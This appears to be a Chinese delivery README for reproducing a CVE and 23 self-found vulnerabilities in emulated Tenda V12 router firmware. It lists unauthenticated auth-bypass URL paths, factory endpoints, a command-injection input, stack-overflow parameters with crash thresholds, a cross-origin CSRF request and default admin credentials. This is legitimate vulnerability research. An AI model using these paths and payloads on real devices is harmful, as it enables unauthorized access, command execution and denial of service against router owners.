# Tenda V12 V56.1.1.11 —— 固件镜像与 CVE 复现交付

本目录交付：Tenda V12 官方固件 V56.1.1.11 的可启动 Docker 镜像（厂商 rootfs + 少量仿真垫片），
种子 CVE-2026-155218（Boa `formImportOMCIShell` 上传脚本被执行）的复现三件套
（PoC / PCAP / 报告），以及多轮深挖累计的 23 条自研发现（`VULN-v12-*`：栈溢出 14、全局 BSS
溢出 DoS 1、写 `.rodata` 默认串 DoS 1、全局写穿状态改变 1、命令注入 2、认证绕过 2、CSRF 1、
未授权工厂接口 1）各自的 PoC / PCAP / 报告（逐条见 §7.1，覆盖与关闭项见 §7.2）。
NVD 关键词扩展检索已执行，无入选候选（见 §8）。

结论速览：**PASS=24**（种子 CVE-2026-155218 + 深挖自研 VULN 23 条；FAIL=0，UNVERIFIED=0）。

## 1. 交付物

| 路径 | 内容 |
|---|---|
| `MANIFEST.json` | 交付契约：镜像 digest + 24 条 PASS 条目（1 种子 CVE + 23 自研 VULN）的结论、证据、nonce、pcap sha256 / 帧数 |
| `REPORT-*.md` | 24 份复现报告（种子 `REPORT-CVE-2026-155218.md` + 深挖 23 份 `REPORT-VULN-v12-*.md`），每份含根因、前置条件、对照与边界 |
| `poc/*.py` | 24 个可独立运行的 PoC（种子 `poc/cve-2026-155218.py` + 深挖 `poc/vuln-v12-*.py`），末行 `REPRO_VERDICT: PASS ...`，把 `REPRO_NONCE` 带进每个请求 |
| `evidence/*.pcap` | 24 份真实抓包（种子 1 + 深挖 23；帧数见文末自动状态表与 `evidence/MAP.tsv`，字节数见各报告 §1） |
| `evidence/SHA256SUMS` | 24 份 PCAP 的校验和 |
| `evidence/MAP.tsv` | 抓包溯源（iface / filter / 起止时间 / 帧数 / sha256 / nonce，24 条） |
| `docs/CVE-2026-155218-nvd-candidates.md` | NVD 关键词扩展候选表（13 命中，0 入选） |

固件来源（构建材料已归档到兄弟构建目录，不在交付目录内）：
`V12v1.0FirmwareV56.1.1.11.zip` sha256
`07d19a092ef42e6589c3347c21211265a66bcf94b22f855a88509dfb40b3c406`（7,178,081 字节，
`https://static.tenda.com.cn/tdeweb/downloads/uploadfile/V12/V12v1.0FirmwareV56.1.1.11.zip`），
解包 `US_V12V1.0re_V56.1.1.11_multi_TDE01.bin` sha256
`3b9a700e71acb1c3c304d73c86afc87f6879cbc61c3e3b5019d12916e8baa277`（7,165,472 字节）。

## 2. 镜像

| 字段 | 值 |
|---|---|
| 镜像 digest | `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86` |
| 应用名:标签 | `tenda-v12:56.1.1.11`（命名空间前缀按脱敏规则不在交付文档中写出，用下方命令自发现） |
| 镜像体积 | `docker image inspect --format '{{.Size}}'` = 11,664,297 字节 |
| 导出 tar | 位于构建归档目录（`<项目>_build/dist/`），sha256 `76ce2ac8bf2df2f8b4e0b5f420a18dd460823977cd672475af939ca6352dac8e`；文件名带命名空间前缀，按脱敏规则不在此写出 |

镜像内容：`FROM scratch`，宿主架构薄用户态（busybox + musl loader + `qemu-mips-static`）+
固件 rootfs（`/v12root`）+ 仿真垫片（见 §6）。厂商 `boa`（`/bin/boa`，sha256
`eb3b4547033954804b68d4f980ed9a59e52a52d2042e055bdc6df629f6eda3ac`，Boa/0.93.15，MIPS32 大端）**未改动**；
`EXPOSE 80/tcp`，`HEALTHCHECK` 请求 `/admin/login.asp` 要求 200 且含 `formLogin`，入口 `/entry.sh`。

## 3. 导入与启动

```bash
docker load -i <交付的 tar 文件>
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56\.1\.1\.11$' | head -1)
docker image inspect --format '{{.Id}}' "$IMG"        # 应为 MANIFEST.json 的 image.digest
docker run -itdP --name v12lab "$IMG"                 # -P：每次分配不同的宿主端口
PORT=$(docker port v12lab 80/tcp | sed 's/.*://')
```

- 就绪时间约 1–2 秒（entry 起 configd → 播种 MIB → 起 boa）；`docker ps` 显示 `(healthy)`。
- 默认管理员凭据：`admin` / `admin`（固件 `/etc/config_default.xml` 的 `SUSER_NAME`/`SUSER_PASSWORD`）。

## 4. 一键验证

```bash
# 1) 登录页 200
curl --noproxy '*' -s -o /dev/null -w '%{http_code}\n' "http://127.0.0.1:$PORT/admin/login.asp"   # 200
# 2) 未登录访问根路径 → 302 到登录页
curl --noproxy '*' -s -o /dev/null -w '%{http_code} %{redirect_url}\n' "http://127.0.0.1:$PORT/"  # 302 .../admin/login.asp
# 3) 跑 PoC（对照 + 登录 + 上传 + 读回证据 + 登出；末行 REPRO_VERDICT: PASS ...）
REPRO_NONCE=RV-local-00000000000000000000 python3 poc/cve-2026-155218.py --target "http://127.0.0.1:$PORT"
# 4) 容器健康
docker ps --filter name=v12lab --format '{{.Status}}'                                            # (healthy)
```

深挖的 23 个 PoC（`poc/vuln-v12-*.py`）用同一 `--target` 接口，例如：

```bash
REPRO_NONCE=RV-local-11111111111111111111 python3 poc/vuln-v12-misc-authbypass.py --target "http://127.0.0.1:$PORT"
```

注意：Boa 崩溃类 PoC（栈溢出 14、全局 BSS 溢出 1、写只读默认串 1，共 16 条）会把 Boa 打死，
跑完需要重启容器（见 §5 与各报告 §2）。其余 8 条（种子 CVE-2026-155218、`cmdi2-*` 2 条命令注入、
`misc-authbypass`、`misc-factory`、`misc2-substrbypass`、`misc2-csrf`、`sweep2-formrconfig-pwd`）
不打死 Boa。

## 5. 已知现象（不是镜像坏了）

- **登录状态按源 IP 记住，不设 cookie**：`POST /boaform/admin/formLogin`
  （`save=Login&username=admin&password=admin`）成功回 `301 /easySet.html`，之后同一源 IP 的请求
  即使不带任何 cookie 也会通过 Boa 的 `Auth /`（`/var/boaSuper.passwd`，由 MIB 的
  `SUSER_NAME`/`SUSER_PASSWORD` 生成）。`POST /boaform/admin/formLogout`（`save=Logout`）清除授权。
  同一容器上重复跑 PoC 之前请先登出（PoC 结尾会自己登出），或换一个全新容器（推荐）。
- **`/boaform/formImportOMCIShell` 的响应没有 HTTP 状态行**：handler 直接往 socket 写裸 HTML
  `OK` 页（`<h4>OK</h4>` + `window.location.replace("/vermod.asp")`）。`curl` 会报 000/空响应，
  `urllib` 会 `BadStatusLine`；PoC 用原始 socket 读回。
- **不存在的静态文件返回空响应**（不是 404）。
- **`/var/boaSuper.passwd` 由 boa 启动时生成**：MIB 里 `SUSER_*` 为空时该文件是空用户名；本镜像的
  entry 已把 `admin`/`admin` 写进 MIB（见 §6）。
- **容器每次重启/重跑**（`docker restart`）会得到新的宿主端口（`-P` 重新分配），用 `docker port` 现查。

## 6. 与真实设备的差异（仿真垫片，厂商 `boa` 未改）

1. 厂商 MIPS32 二进制在 arm64 宿主上通过 `qemu-mips-static` 7.2.22 + `chroot /v12root` 运行。
2. `/bin/configd` 打了补丁（`mib_init()` 强制成功）：`/proc/mtd` 与 `/dev/mtdN` 是为了满足
   libmib `flashdrv_init()` 造的零字节文件，MIB 头校验必然失败；entry 用 `/bin/mib set` 把
   `SUSER_NAME`/`SUSER_PASSWORD` 置为 `config_default.xml` 的 `admin`/`admin`
   （真实 `loadconfig` 在 qemu-user 下 SIGBUS，跑不起来）。
3. MTD ioctl（`MEMGETINFO 0x40204d01`）由 `LD_LIBRARY_PATH` 影子库 `alt/libgcc_s.so.1` 模拟
   （按 `/dev/mtdN` 文件大小回填 `size`/`erasesize`）。
4. chroot 里的 `/bin/sh` 指向宿主架构 busybox（`/hostsh/sh` → `/bin/hbb`）：qemu-user 无法
   `execve` guest 二进制（"Exec format error"），而厂商 handler 的 sink 就是
   `system("/bin/sh /tmp/omcishell")`。真实设备的 `/bin/sh` 是厂商 MIPS busybox；两者都是
   busybox sh 执行上传脚本。
5. 真实设备 `/home/httpd` 在只读 squashfs；本 chroot 可写，PoC 把标记写到 web 目录再用 HTTP 读回
   （仅取证便利）。真实攻击者会写 `/var/tmp`（chroot 内即 `/tmp`）等可写目录。
6. 只跑 configd + boa；`/etc/rc` 的其余 daemon（systemd/startup/flatfsd…）不跑，与利用链无关。

## 7. CVE-2026-155218 复现要点

- 漏洞：厂商 boa 的 `formImportOMCIShell`（boa `0x495fac`，URL `/boaform/formImportOMCIShell`）
  把 multipart 上传的内容写进 `/tmp/omcishell` 并 `system("/bin/sh /tmp/omcishell")`。
- **需要管理员会话**：未登录请求被 302 到 `/admin/login.asp`（对照，实测）；
  公告标题的 "unauthenticated" 与实测/正文不符（详见报告 §1/§6）。
  登录后按源 IP 授权且无 CSRF token → 存在 admin-CSRF 触发面。
- 复跑：

```bash
docker rm -f v12lab 2>/dev/null; docker run -itdP --name v12lab "$IMG"
PORT=$(docker port v12lab 80/tcp | sed 's/.*://')
REPRO_NONCE=RV-demo-0000000000000000 python3 poc/cve-2026-155218.py --target "http://127.0.0.1:$PORT"
```

- 抓包验证（macOS 上 `capture-pcap.sh stop` 靠 `/proc` 找 dumpcap，Darwin 没有 `/proc`，
  故用「手工 start → 等 dumpcap 按 `--max-secs` 自动退出 → stop/archive → `repro-verify.sh --nonce`
  复核」；Linux 上可直接 `repro-verify.sh ... --capture-port`）：见报告 §4。

## 7.1 深挖结果：自研 VULN 条目（23 条，PASS）

深挖（第 1–5 轮；非单 CVE 种子流程，未做 NVD 扩展）在同一镜像上累计交付 23 条自研发现，均登记为
`VULN-v12-*`，每条都有 PoC / PCAP / 报告三件套（§1 表，逐条状态见文末自动状态表）。
「边界」列写的是每条定界到的证据强度：`Boa 崩溃（DoS）` 表示只证明到进程崩溃，未构造可控
`$ra`/ROP，**不声称 RCE**；`状态改变` 表示只证明到可观察状态改变，不宣称崩溃或提权。

| ID | 类别 | handler / 参数 — 入口（POST 为 `x-www-form-urlencoded`） | 根因（地址 / 阈值） | 边界 |
|---|---|---|---|---|
| VULN-v12-bof-forml2tp | 栈溢出 | `formL2TP` / `server` — POST `/boaform/formL2TP` | `strcpy@0x43bf10`（目标 fp+0x3a4，栈帧 0x580）；≥468 字节覆盖 saved `$fp`/`$ra` | Boa 崩溃（DoS）；管理员会话路径定界 |
| VULN-v12-bof-formwlansetup | 栈溢出 | `formWlanSetup` / `ssid` — POST `/boaform/formWlanSetup` | `strcpy@0x44c7b4`（目标 fp+0x147，栈帧 0x240）；≥241 字节 | Boa 崩溃（DoS）；管理员会话路径定界 |
| VULN-v12-bof2-formsetlanipv6 | 栈溢出 | `formSetLanIpv6` / `DNS1`（需先过 `dhcpMode=1` 等前置字段）— POST `/boaform/formSetLanIpv6` | `strcpy@0x431850`（目标 fp+0x144，栈帧 0x180）；≥52 字节 | Boa 崩溃（DoS）；管理员会话路径定界 |
| VULN-v12-bof3-forml2tp | 栈溢出 | `formL2TP` / `username`（≥314）、`password`（≥283）、`tunnel_secret`（≥347，需 `tunnel_auth` 非空）— POST `/boaform/formL2TP` | `strcpy@0x43c194`(fp+0x43e) / `0x43c1e4`(fp+0x45d) / `0x43c0ac`(fp+0x41d)，同一栈帧 0x580 | Boa 崩溃（DoS）；管理员会话路径定界 |
| VULN-v12-bof3-formsetvpn | 栈溢出 | `formSetVPN` / l2tp 分支 `userName`（≥150）、`server`（≥304）、`password`（≥119）— POST `/boaform/formSetVPN` | `strcpy@0x43ddfc`(fp+0x21a) / `0x43dda0`(fp+0x180) / `0x43de58`(fp+0x239)，栈帧 0x2b8；需先 `formL2TP addL2TP=1` 建链 0x190 | Boa 崩溃（DoS）；管理员会话路径定界；与 `sweep2-formsetvpn-server` 同 handler 不同分支（见下注） |
| VULN-v12-bof4-formsettelnet | 栈溢出（错误响应 cJSON，error-path） | `formSetTelnet` / `telnetEn=`（空/缺省走错误文案）— POST `/boaform/formSetTelnet` | `strcpy@0x4c37a8`（fp+0xac，64B 缓冲）：错误响应 cJSON 串 74 字符覆盖 saved `$fp@+0x44(68)` / `$ra@+0x48(72)`，`jr $ra` → 0x0a7d0020；成功路径 JSON 17 字符不溢出 | Boa 崩溃（DoS）；未构造可控 `$ra`/ROP，不声称 RCE；管理员会话路径定界 |
| VULN-v12-cmdi1-formdhcpv6 | 栈溢出 | `formDhcpv6` / `nameServerIP` — POST `/boaform/formDhcpv6Server` | `strcpy@0x467378`（目标 fp+0xa8，栈帧 0x128）；≥120 字节 | Boa 崩溃（DoS）；管理员会话路径定界 |
| VULN-v12-cmdi1-formdhcpv6-domainstr | 栈溢出 | `formDhcpv6` / `domainStr` — POST `/boaform/formDhcpv6Server` | `strcpy@0x46784c`（目标 fp+0xa8，栈帧 0x128）；≥120 字节 | Boa 崩溃（DoS）；管理员会话路径定界 |
| VULN-v12-cmdi1-formdomainblk | 栈溢出 | `formDOMAINBLK` / `blkDomain` — POST `/boaform/formDOMAINBLK` | `strcpy@0x4c3fe8`（目标 fp+0xa8，栈帧 0x128）；≥120 字节 | Boa 崩溃（DoS）；管理员会话路径定界 |
| VULN-v12-cmdi1-formipv6route | 栈溢出 | `formIPv6Route` / `destNet` — POST `/boaform/formIPv6Routing` | `strcpy@0x4b4c60`（目标 fp+0xac，栈帧 0x190）；≥220 字节 | Boa 崩溃（DoS）；管理员会话路径定界 |
| VULN-v12-cmdi1-formipv6route-nexthop | 栈溢出 | `formIPv6Route` / `nextHop` — POST `/boaform/formIPv6Routing` | `strcpy@0x4b4f20`（目标 fp+0xd4，栈帧 0x190）；≥180 字节 | Boa 崩溃（DoS）；管理员会话路径定界 |
| VULN-v12-sweep2-formpptp-server | 栈溢出 | `formPPtP` / `server` — POST `/boaform/formPPtP`（未授权路径 `/boaform/adminX/boaform/admin/formPPtP`） | `strcpy@0x43abb0`（fp+0x3c8，栈帧 0x558）；saved `$fp` 偏移 392，≥392 字节 | Boa 崩溃（DoS）；经未授权前缀绕过路径定界（普通路径对照 302） |
| VULN-v12-sweep2-formurl-urlfqdn | 栈溢出 | `formURL` / `urlFQDN`（`addFQDN` 非空）— POST `/boaform/formURL`（未授权路径 `…/admin/formURL`） | `strcpy@0x4c4a54`（fp+0xd8，栈帧 0x160）；saved `$fp` 偏移 128，≥128 字节 | Boa 崩溃（DoS）；经未授权前缀绕过路径定界 |
| VULN-v12-sweep2-formsetvpn-server | 栈溢出 | `formSetVPN` / pptp 分支 `server`（`clientEn=1&clientType=pptp`，需 0x18f 链，由未授权 `formPPtP addPPtP` 建）— POST `/boaform/formSetVPN`（未授权路径 `…/admin/formSetVPN`） | `strcpy@0x43d974`（fp+0xb8，栈帧 0x2b8）；saved `$fp` 偏移 504，≥504 字节 | Boa 崩溃（DoS）；经未授权前缀绕过路径定界；与 `bof3-formsetvpn` 同 handler 不同分支（见下注） |
| VULN-v12-sweep2-formwanredirect-if | 全局 BSS 溢出 DoS | `formWanRedirect` / `if` — POST `/boaform/formWanRedirect`（未授权路径 `…/admin/formWanRedirect`） | `strcpy@0x4b2f54`（目标全局 `0x530b48`，无长度检查）；724 字节存活、725 字节后 Boa 死 | Boa 崩溃（DoS）；经未授权前缀绕过路径定界 |
| VULN-v12-sweep1-formdhcpd-dhcpdns | 写 `.rodata` 默认串 DoS | `formDhcpd` / 缺 `dhcpdns` 参数（门控 `dhcpdenable=2` & `dhcpSubnetMask=255.255.255.0`）— POST `/boaform/formDhcpServer` | `boaGetVar@0x473e20` 缺字段返回 `.rodata` 默认空串 `0x4e0ba8`（映射为 `r--p`），`sb@0x473e54` 原地写 → SIGSEGV | Boa 崩溃（DoS）；带 `dhcpdns=1` 对照 200 存活；管理员会话路径定界 |
| VULN-v12-sweep2-formrconfig-pwd | 全局写穿（状态改变） | `formRconfig` / `pwd` — POST `/boaform/formRconfig`（未授权路径 `…/admin/formRconfig`） | `strcpy@0x49dcec` → `g_rUserPass@0x530ff4`(31B) 无长度校验（`boaAddUser` 空桩恒返 0）；`pwd` 偏移 32 写穿 `g_login_username@0x531014`（页面 Login User `admin`→`PWNED`） | 只到状态改变，不崩溃，不称 RCE / 认证绕过（pwd ≤65536、uid ≤100KB 均存活）；经未授权前缀绕过路径定界 |
| VULN-v12-cmdi2-formpingv6 | 命令注入 | `formPingV6` / `pingV6Addr` — POST `/boaform/formPingV6`（未授权路径 `/boaform/adminX/boaform/admin/formPingV6`） | 拼进 `va_cmd('/bin/sh','-c','ping6 -c 4 <input> > /tmp/ping6.tmp 2>&1')`，`; echo <token> > web/pv6; #` 被执行 | 命令执行实测；未授权路径依赖 `VULN-v12-misc-authbypass`（修复后仍需管理员会话） |
| VULN-v12-cmdi2-formsetqosbandwidth | 命令注入 | `formSetQosBandwidth` / `qosList` 换行 — POST `/boaform/formSetQosBandwidth`（未授权路径 `/boaform/adminX/boaform/admin/formSetQosBandwidth`） | `qos_ip_range_operate` 构造 `system("sh /etc/ip_range.sh <n> add <slot> …")`，第二行命令被执行 | 命令执行实测；未授权路径依赖 `VULN-v12-misc-authbypass`（修复后仍需管理员会话） |
| VULN-v12-misc-authbypass | 认证绕过 | `auth_authorize@0x42122c` 前缀边界缺陷（`handleForm@0x42343c` 用 `strstr` 取函数名）— 未登录 GET `/boaform/adminX/boaform/admin/formGetInfo` | 路径段 `adminX` 让 `Auth /boaform/admin` 前缀比较通过但边界检查失败，直接判已授权 → 未登录可达全部已注册 handler | 绕过实测（200 JSON）；边界合规孪生路径对照 302 |
| VULN-v12-misc2-substrbypass | 认证绕过 | `auth_authorize` 的 `"/common"` / `"/lang"` `strstr` 子串豁免 — 未登录 GET `/boaform/common/boaform/admin/formGetInfo`（`/boaform/langX/…` 同效） | 整串子串判 `/common` / `/lang` → 未授权放行任意已注册 handler；`/boaform/Xcommon/…`（无子串）对照 302 | 绕过实测（200 JSON）；与 `misc-authbypass` 是两条不同根因 |
| VULN-v12-misc-factory | 未授权工厂接口 | `process_header_end@0x41b154` 的 3 个预认证分支 — 未登录 GET `/into_factory`、`/exit_factory`、`/goform/ate` | 路径子串命中即 `system()`（写 `/var/resv/ateflag`）或 `va_cmd("/bin/ate")`，在 `auth_authorize` 之前执行 | 未登录即触发（实测）；同形 `/xinto_factory` 对照 302 |
| VULN-v12-misc2-csrf | CSRF | 写配置 handler 无 CSRF token、不校验 Origin/Referer/Sec-Fetch-Site（本次用 `formSetDDNS`）— 跨源 POST `/boaform/formSetDDNS` | 管理员已登录（IP 会话、无 cookie）时带 `Origin: http://evil.example` 的跨源 POST → 200 `errCode 0`，`formGetDDNS` 回读新增账号；未登录/登出后同一 POST → 302 | 需受害者已登录的管理员会话；状态改变实测（DDNS 账号），不称 RCE |

注：`VULN-v12-bof3-formsetvpn`（`formSetVPN` 的 l2tp 分支，登录会话路径）与
`VULN-v12-sweep2-formsetvpn-server`（同一 handler 的 pptp 分支，经未授权前缀绕过）是同一 handler
的不同分支、不同 sink（`0x43ddfc`/`0x43dda0`/`0x43de58` vs `0x43d974`），保留为两条条目。

边界说明：

a. 这 23 条都是**自研发现**（`VULN-*` slug），不是公开 CVE；各自报告 §1 写明了发现来源与静态依据，
   下一步是否向厂商/CNVD 报送由用户决定。
b. 内存破坏类共 17 条 = 栈溢出 14 + 全局 BSS 溢出 1（`formWanRedirect`）+ 写 `.rodata` 默认串 1
   （`formDhcpd`）+ 全局写穿 1（`formRconfig`）。前 16 条只证明到 **Boa 进程崩溃（DoS）**：
   对照请求 HTTP 200/301/200 且 Boa 存活，超阈值请求无响应 / 连接关闭，随后
   `GET /admin/login.asp` 连接失败；**未构造可控 `$ra`/ROP，不声称 RCE**。`formRconfig` 只证明到
   可观察状态改变（不崩溃），同样不称 RCE、不称认证绕过。
   - 12 条以**管理员会话路径**定界（默认 `admin`/`admin`，按源 IP 授权、无 cookie）：`bof-*` 2 条、
     `bof2-*` 1 条、`bof3-*` 2 条、`bof4-*` 1 条、`cmdi1-*` 5 条、`sweep1-formdhcpd-dhcpdns` 1 条；
   - 另 5 条以**未授权前缀绕过路径**定界（`sweep2-*` 的 4 条内存破坏 + `formRconfig`），普通路径对照
     302 到登录页，其可达性依赖 `VULN-v12-misc-authbypass`（或 `VULN-v12-misc2-substrbypass`）。
   - 由于同一前缀缺陷存在，登录会话路径的条目也都可经 `/boaform/adminX/boaform/admin/<handler>`
     变为未授权触发；本轮到 DoS 的定界沿用各报告实际测过的路径。
c. 2 条命令注入（`VULN-v12-cmdi2-*`）PoC 走的「未授权」路径依赖 `VULN-v12-misc-authbypass`：
   普通路径 `/boaform/<handler>` 未登录被 302 到登录页（对照），走
   `/boaform/adminX/boaform/admin/<handler>` 才进入 handler。**修复该认证绕过后，这两条仍需管理员
   会话**（handler 自身无认证检查，Boa 的授权门是唯一拦路虎）。
d. `v12-cmdi1` / `v12-cmdi2` / `v12-bof` / `v12-bof2` / `v12-misc` / `v12-sweep1` / `v12-sweep2` /
   `v12-bof3` / `v12-bof4` / `v12-misc2` 是并行分线 / 轮次代号（每条线的漏洞 ID 前缀），
   **不严格对应漏洞类别**——`cmdi1` 线实际交付的是 5 条栈溢出（4 个 handler：`formDhcpv6` 的
   `nameServerIP` / `domainStr`、`formDOMAINBLK` 的 `blkDomain`、`formIPv6Route` 的 `destNet` /
   `nextHop`），不是命令注入；`sweep1` / `sweep2` 是第三轮切片 1 / 切片 2 穷尽扫代号，`sweep2` 交付
   4 条内存破坏 DoS + 1 条全局写穿状态改变；`bof3` / `bof4` 是第三 / 四轮内存破坏复核，`misc2` 是
   第三轮 misc 线新增 2 条。

## 7.2 深挖覆盖与关闭项

覆盖口径：厂商 `boa` 的 **119 个 `form*` handler**（切片 1 60 + 切片 2 59，字母序）逐个判定，
另加 boa HTTP 解析/授权面与剩余静态候选逐条关闭。四份覆盖台账在兄弟构建归档目录
（`<项目>_build/coordination/`）：`coverage-v12cmdi1.md`（切片 1，60 handler）、
`coverage-v12cmdi2.md`（切片 2，59 handler）、`coverage-v12bof.md`（剩余静态候选逐个关闭）、
`coverage-v12misc.md`（boa HTTP 面 18 项候选）。**四份台账均无未决漏洞项。**

切片统计（台账口径，按台账原数）：

| 切片 | 合计 | PASS（已交付） | 他线去重 / 转出 | 有界检查 | 非可控 | 无候选 |
|---|---|---|---|---|---|---|
| 切片 1（60） | 60 | 4（含 `sweep1-formdhcpd-dhcpdns`） | 2（`formIPsec`、`formL2TP` 其余 sink → v12bof） | 13 | 3 | 38 |
| 切片 2（59） | 59 | 5（`sweep2-*`） | 3（已交付他线）+ 1（`formWlSiteSurvey` → v12bof，后关闭不可达） | 10 | 0 | 40 |

关闭项汇总（按四份台账原文）：

- **formIPsec 三个 key sink 关闭（qemu-user 模拟副作用，不交付）**：`esp_ekey@0x441158`、
  `esp_akey@0x4413ac`、`ah_key@0x4416e8` 三个无界 `strcpy` 在本镜像不可达——任何 `saveConf` 非空的
  请求先在 `0x4403bc` 的未对齐 `lw`（`$t8=$fp+0xf5`）触发 MIPS Address Error，qemu-user 直接给
  guest 发 `SIGBUS si_code=1(BUS_ADRALN)`，Boa 退出，无法建立「短值存活 / 长值崩溃」对照。
  判为 qemu-user 模拟副作用（真机由内核 `do_ade` 仿真继续执行），不作为固件漏洞交付。
  `formIPsec` 的 `remoteip` sink 先经 `inet_aton` 校验（合法 IPv4 ≤15 字节 < 到 saved `$fp` 的
  28 字节），有界关闭。
- **formWlSiteSurvey 不可达**：`POST /boaform/formWlSiteSurvey` 任意字段返回 200 空 body 提前返回，
  `key0@0x46062c` / `pskValue@0x460c18` 两个 sink 未执行到（key0=452 不崩）。
- **formSetIP / formSetReservedIP 同属未对齐 SIGBUS 模拟副作用**：`/boaform/formSetIP` 映射到
  `formSetReservedIP@0x47805c`，`0x478384 lw` 读 `inet_pton` 写进 `$fp+0x52`（非 4 字节对齐）触发
  SIGBUS（与 formIPsec 同型）；无越界写、无请求可控数据，不交付。
- **`mib_set` 读回二次路径全部有界，无新 PASS**：全 handler / 全函数静态扫 + 动态抽查；`mib_get`
  拷贝长度取 MIB 记录 size（id 9=31、id 16=1、id 79/80=31、id 201=42），读回缓冲 56 / 120 / ≥4
  字节（31 ≤ 56、1 ≤ 1）；id 79/80/201 无任何读回；读回值只进 `strcmp` 后 `mib_set`。
- **formDhcpd 空 `dhcpdns` / `dhcpdns=0` 的 nanosleep 是实验环境产物、非漏洞**：`restart_dhcp()`
  拉起 `/bin/udhcpd` 后无超时等 `/var/run/udhcpd.pid`；本容器里 qemu-user 无法 `execve` guest MIPS
  `/bin/udhcpd`（`errno=8 ENOEXEC`），pid 文件永不出现 → 200ms nanosleep 循环。真机一次即退出，
  判为环境产物，不是漏洞。
- **HTTP 解析层 DoS 有界**：URI 2000–4000 字节 → `400 Bad Request`；6000+/12000 字节 URI、
  16000 字节单头 → 连接静默断开但 boa 存活（后续请求 200）；200 个请求头 → 200 正常。
- **路径穿越 / 任意文件读不可达**：`../`、`%2e%2e%2f`、`..%2f`、双重编码、`%00` 均空响应 / 404；
  normalize 删 `../`、折 `//`，无越界读。
- **`boaFormDefineUserMgmt` 空桩**：`0x4242f4` 直接 return，无 handler 经它注册；全部 handler 走
  `boaFormDefine@0x421ae0`。
- **认证绕过入口已穷尽**：`process_header_end` 在 `auth_authorize` 之前只有 3 个工厂分支
  （已交付 `VULN-v12-misc-factory`）；`auth_authorize` 的放行只有 `/common`、`/lang` 子串
  （已交付 `VULN-v12-misc2-substrbypass`）与 9 个精确登录资源（登录页 CSS/JS/图片、`formLogin`、
  `formLoginMultilang`、`/favicon.ico`），均为设计内登录页资源；未授权可达任意 `boaFormDefine`
  handler 的路径 = `adminX` 前缀边界缺陷 + `/common`/`/lang` 子串豁免两条（均已交付）。
- **其它关闭项**（`coverage-v12misc.md`）：`.asp` / `share.js` 走静态分支（无模板 / 命令执行）；
  改密码绕过旧密码（两处都校验 oldpass）；登录锁定 / 状态机（计数与锁页存在）；会话机制（IP 绑定、
  无 cookie）；信息泄露（未授权下读不到密码 / hash）；`formSetTelnet` / `formSetIP` 成功路径崩溃
  线索已转 v12bof 复核（前者判为**错误响应 cJSON 栈溢出** → `VULN-v12-bof4-formsettelnet`，后者见
  上条）；默认口令 `admin`/`admin` 属既有事实。
- **切片 2 命令注入交叉确认**：shell sink 可达集合 = `{formPingV6, formSetQosBandwidth}`，无第三处
  （`formWsc` 的 9 处 shell sink 输入要么固定串、要么经 `CheckPINCode_s` / `atoi` 校验）。

台账口径说明：切片扫描的一手 taint 是「请求参数 → 拷贝 / 格式化」。切片 2 台账把 `formSetTelnet`
记为「无候选」（`getvars=1`，tainted sink calls=0）；`VULN-v12-bof4-formsettelnet` 的溢出源是**错误
响应 cJSON 串**（非请求参数直接进入拷贝），由第四轮另行复核发现，不改变切片台账的统计口径。

## 8. NVD 关键词扩展检索

- 执行：`nvd-search.sh --seed CVE-2026-155218 --project . --out work/... --write-doc docs/CVE-2026-155218-nvd-candidates.md`
- 结果：`NVD_SEARCH: OK found=13 selected=0 channel=api keyword=Tenda V12 degraded=1`
  （种子在 NVD 无可用 CPE → 降级为按 `MANIFEST.software` 关键词 "Tenda V12" 检索，网页通道无结果，
  走 NVD API keywordSearch）。
- 13 条候选全部 `skipped`：11 条 `other-product`（Tenda F3 的 `V12.xx` 固件版本号、AX1806 的
  `v12` 参数、N301 的 `v12.x` 固件等，不是 V12 型号），2 条 `av-not-network`。
- 已选 0 条 → **无候选需要复现**；候选表见 `docs/CVE-2026-155218-nvd-candidates.md`。

## 9. 边界与安全声明

- 仅在本地 Docker 实验环境验证（macOS arm64 + Docker Desktop，`qemu-mips-static` + chroot）；
  未在物理设备、WAN 侧或其它型号/固件版本上验证。
- 容器无提权参数（无 `--privileged` / `--cap-add` / `--network host` / `--device`），未改宿主网络。
- 交付目录只含 PCAP / POC / 文档 / 清单；构建材料（`docker/`、`fw/`、`work/`、`dist/`）已归档到
  兄弟构建目录。
- 深挖 23 条（`VULN-v12-*`）为自研发现，非公开 CVE。内存破坏类 17 条：栈溢出 14、全局 BSS 溢出 1
  （`formWanRedirect`）、写 `.rodata` 默认串 1（`formDhcpd`）共 16 条只证明到 Boa 进程崩溃（DoS），
  未构造可控控制流，不声称 RCE；`formRconfig` 的全局写穿只证明到可观察状态改变（不崩溃），
  不称 RCE、也不称认证绕过。2 条命令注入的「未授权」路径依赖 `VULN-v12-misc-authbypass`
  （修复该绕过后仍需管理员会话）。详见 §7.1 与 §7.2。
- 全部 24 条只在上述本地 Docker 实验环境（镜像 digest 见 §2、仿真垫片见 §6）验证；`qemu-user` 的
  未对齐 `lw` SIGBUS 判为模拟副作用（formIPsec / formSetReservedIP），不作为固件漏洞交付。

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-155218 | PASS | 110 | evidence/CVE-2026-155218.pcap | poc/cve-2026-155218.py | REPORT-CVE-2026-155218.md | unauth POST /boaform/formImportOMCIShell -> 302 /admin/login.asp (rejected, no exec); login admin/admin -> 301 /easySet.html (IP-tracked session, no cookie); auth multipart POST (field binary) -> handler wrote /tmp/omcishell and ran system('/bin/sh /tmp/omcishell') -> uploaded script wrote webroot proof -> GET /proof.txt 200 token=RV-e0d61701a6daf72a00cf5b6e; logout restores 302 |
| VULN-v12-misc-authbypass | PASS | 84 | evidence/VULN-v12-misc-authbypass.pcap | poc/vuln-v12-misc-authbypass.py | REPORT-VULN-v12-misc-authbypass.md | unauth GET /boaform/formGetInfo -> 302 login; unauth GET /boaform/admin/boaform/admin/formGetInfo -> 302 login; unauth GET /boaform/adminX/boaform/admin/formGetInfo -> 200 JSON lanIp/lanMask; unauth GET /boaform/adminX/boaform/admin/easySetupInfo -> 200 JSON; unauth POST /boaform/adminX/boaform/admin/formImportOMCIShell -> handler error page (not 302); /easySet.html stays 302 (no login) token=RV-2336986b7399057c601336c6 |
